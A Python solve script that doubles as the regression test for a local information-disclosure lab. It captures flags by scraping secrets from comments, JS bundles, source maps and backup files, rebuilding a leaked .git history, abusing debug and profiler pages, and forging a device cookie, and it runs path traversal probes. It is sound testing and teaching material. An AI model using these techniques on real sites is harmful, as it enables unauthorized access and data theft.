#!/usr/bin/env python3
"""Solves every challenge of the information disclosure lab the intended way, over HTTP only.

    python3 labs/info-disclosure/tests/solve.py              # all ten
    python3 labs/info-disclosure/tests/solve.py git office   # only these

It is the lab's regression test and, read top to bottom, a compact walkthrough. Spoilers.
"""
import base64
import hashlib
import os
import re
import sys
import time
import urllib.request
import zlib

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "..", "tests"))
from labkit import Client, FLAG_RE  # noqa: E402

LAB = "info-disclosure"
APP = os.environ.get("LEAK_APP_URL", "http://127.0.0.1:8300")
URLS = [APP]

web = Client(APP)


def need(condition, message):
    if not condition:
        raise AssertionError(message)


def one_flag(text, what):
    found = set(FLAG_RE.findall(text))
    need(len(found) == 1, "%s: expected one flag, found %d in %r" % (what, len(found), text[-300:]))
    return found.pop()


# 1 ---------------------------------------------------------------------------------------
def comment():
    """The page looks clean. Its source has a note between two developers."""
    code = re.search(r"invite code: (BETA-[0-9A-F]{6})", web.get("/").text)
    need(code, "the home page should carry the comment")
    need(web.get("/beta", params={"invite": "BETA-000000"}).status == 403, "a wrong invite should be refused")
    return one_flag(web.get("/beta", params={"invite": code.group(1)}).text, "comment")


# 2 ---------------------------------------------------------------------------------------
def listing():
    """robots.txt names the folder nobody should index. The folder lists its own files."""
    need("Disallow: /exports/" in web.get("/robots.txt").text, "robots.txt should name the folder")
    need("berth-holders-2026.csv" in web.get("/exports/").text, "the folder should list its files")
    return one_flag(web.get("/exports/berth-holders-2026.csv").text, "listing")


# 3 ---------------------------------------------------------------------------------------
def bundle():
    """The script every page loads has a key in it, and the address the key is for."""
    script = web.get("/assets/app.min.js").text
    key = re.search(r'"(sw_live_[0-9a-f]{16})"', script)
    need(key and "/api/v1/export/berths" in script, "the bundle should carry the key and the endpoint")
    need(web.get("/api/v1/export/berths").status == 401, "the export should want a key")
    return one_flag(web.get("/api/v1/export/berths", headers={"X-Api-Key": key.group(1)}).text, "bundle")


# 4 ---------------------------------------------------------------------------------------
def sourcemap():
    """The minified script says where its source map is. The map has the files that were left out of the bundle."""
    need("sourceMappingURL=booking.min.js.map" in web.get("/assets/booking.min.js").text, "the script should point at its map")
    source = "\n".join(web.get("/assets/booking.min.js.map").json()["sourcesContent"])
    path = re.search(r"MOORINGS_REPORT = '([^']+)'", source).group(1)
    key = re.search(r"REPORT_KEY = '([^']+)'", source).group(1)
    need(web.get(path, params={"key": "rk_0000000000"}).status == 403, "a wrong key should be refused")
    return one_flag(web.get(path, params={"key": key}).text, "sourcemap")


# 5 ---------------------------------------------------------------------------------------
def backup():
    """config.php runs and shows nothing. The copy somebody made of it is not PHP for the server."""
    need(web.get("/config.php").status == 200 and web.get("/config.php").text.strip() == "", "config.php should print nothing")
    for miss in ("/config.php~", "/config.php.old", "/config.php.save", "/config.bak"):
        need(web.get(miss).status == 404, "%s should not exist" % miss)
    return one_flag(web.get("/config.php.bak").text, "backup")


# 6 ---------------------------------------------------------------------------------------
def errors():
    """A parameter of the wrong kind breaks the API, and the page for developers comes out."""
    need("tides" in web.get("/api/v1/tides", params={"date": "2026-12-28"}).json(), "the API should answer")
    need(web.get("/api/v1/tides", params={"date": "tomorrow"}).status == 400, "a bad date should get a polite answer")
    broken = web.get("/api/v1/tides?date[]=1")
    need(broken.status == 500 and "TypeError" in broken.text and "/api/v1/internal/report" in broken.text, "an array should bring out the debug page")
    token = re.search(r"it_[0-9a-f]{12}", broken.text).group(0)
    need(web.get("/api/v1/internal/report", params={"token": "it_000000000000"}).status == 403, "a wrong token should be refused")
    return one_flag(web.get("/api/v1/internal/report", params={"token": token}).text, "errors")


# 7 ---------------------------------------------------------------------------------------
def headers():
    """Every answer of the API has a header that links to its own debug profile."""
    link = web.get("/api/v1/tides").headers.get("X-Debug-Token-Link")
    need(link and link.startswith("/_profiler/"), "the API should send the profiler link")
    need(web.get("/_profiler/000000").status == 404, "a wrong profiler token should not exist")
    return one_flag(web.get(link).text, "headers")


# 8 ---------------------------------------------------------------------------------------
def git():
    """The .git folder was deployed with the site. The secret was removed in the second commit, and the first is still there."""
    def obj(sha):
        raw = zlib.decompress(urllib.request.urlopen("%s/.git/objects/%s/%s" % (APP, sha[:2], sha[2:]), timeout=20).read())
        head, body = raw.split(b"\0", 1)
        return head.split()[0].decode(), body

    need(web.get("/.git/HEAD").text.strip() == "ref: refs/heads/main", "HEAD should be readable")
    need(web.get("/.git/").status in (403, 404), "the folder itself should not list its files")
    commit, flags = web.get("/.git/refs/heads/main").text.strip(), set()
    while commit:
        _, body = obj(commit)
        fields = dict(line.split(" ", 1) for line in body.decode().split("\n\n")[0].splitlines())
        _, tree = obj(fields["tree"])
        while tree:
            mode_name, rest = tree.split(b"\0", 1)
            blob, tree = rest[:20].hex(), rest[20:]
            flags |= set(FLAG_RE.findall(obj(blob)[1].decode("utf-8", "replace")))
        commit = fields.get("parent")
    need(len(flags) == 1, "the history should hold one secret, found %d" % len(flags))
    return flags.pop()


# 9 ---------------------------------------------------------------------------------------
def api():
    """The crew page shows names and roles. The API it reads sends everything the office knows."""
    master = next(member for member in web.get("/api/v1/crew").json()["crew"] if member["api_token"])
    need("api_token" not in web.get("/crew").text, "the page itself should not show the token")
    need(web.get(master["links"]["ledger"]).status == 401, "the ledger should want a token")
    return one_flag(web.get(master["links"]["ledger"], headers={"Authorization": "Bearer " + master["api_token"]}).text, "api")


# 10 --------------------------------------------------------------------------------------
def office():
    """Three leaks, one door: how the device cookie is made, the salt it is made with, and whose number to put in it."""
    source = "\n".join(web.get("/assets/office.min.js.map").json()["sourcesContent"])
    need("sha1( staffId + ':' + DEVICE_SALT )" in source, "the source map should explain the cookie")
    need(web.get("/healthz").json().get("details") == "/healthz?full=1", "the health check should point at its long version")
    salt = web.get("/healthz", params={"full": "1"}).json()["env"]["SLIPWAY_DEVICE_SALT"]
    crew = {member["role"]: member["id"] for member in web.get("/api/v1/crew").json()["crew"]}

    def device(staff, salt):
        return base64.b64encode(("%s:%s" % (staff, hashlib.sha1(("%s:%s" % (staff, salt)).encode()).hexdigest())).encode()).decode()

    def visit(cookie):
        return Client(APP).get("/office", headers={"Cookie": "sw_device=" + cookie}).text

    need("not one we remember" in visit(device(crew["Harbour master"], "ds_000000000000")), "a cookie made with another salt should be refused")
    need("FLAG{" not in visit(device(crew["Berthing master"], salt)), "only the harbour master's device opens the ledger")
    return one_flag(visit(device(crew["Harbour master"], salt)), "office")


CHALLENGES = [
    ("comment", comment), ("listing", listing), ("bundle", bundle), ("sourcemap", sourcemap), ("backup", backup),
    ("errors", errors), ("headers", headers), ("git", git), ("api", api), ("office", office),
]


# What must NOT work: a flag must only be where its own leak leads.
def isolation():
    problems = []
    for path in ("/", "/berths", "/tides", "/crew", "/status", "/office", "/beta", "/robots.txt", "/exports/", "/exports/README.txt", "/exports/dues-2026-q4.csv",
                 "/healthz?full=1", "/api/v1/crew", "/api/v1/tides", "/assets/app.min.js", "/assets/crew.min.js", "/assets/booking.min.js", "/assets/booking.min.js.map",
                 "/assets/office.min.js.map", "/config.php", "/.git/config", "/.git/logs/HEAD"):
        if FLAG_RE.search(web.get(path).text):
            problems.append("%s shows a flag" % path)
    for path in ("/etc/websec/app.php", "/../etc/websec/app.php", "/exports/..%2f..%2f..%2fetc%2fwebsec%2fapp.php", "/assets/..%2f..%2flib%2fbootstrap.php", "/lib/bootstrap.php"):
        reply = web.get(path)
        if reply.status == 200 and ("flags" in reply.text or "<?php" in reply.text):
            problems.append("%s is served" % path)
    return problems


def solve_all(only=None):
    """Returns (challenge, flag, seconds, error) rows, plus one row per isolation problem."""
    results = []
    for slug, solver in CHALLENGES:
        if only and slug not in only:
            continue
        started = time.monotonic()
        try:
            flag = solver()
            error = None if flag and FLAG_RE.fullmatch(flag) else "no flag came back"
        except Exception as problem:  # noqa: BLE001
            flag, error = None, "%s: %s" % (type(problem).__name__, problem)
        results.append((slug, flag, time.monotonic() - started, error))
    if not only:
        try:
            problems = isolation()
        except Exception as problem:  # noqa: BLE001
            problems = ["%s: %s" % (type(problem).__name__, problem)]
        results += [("isolation", None, 0.0, problem) for problem in problems]
    return results


if __name__ == "__main__":
    failed = 0
    for slug, flag, seconds, error in solve_all(set(sys.argv[1:])):
        if error:
            failed += 1
        print("%-4s %-14s %5.1fs  %s" % ("FAIL" if error else "ok", slug, seconds, error or flag or ""))
    sys.exit(1 if failed else 0)
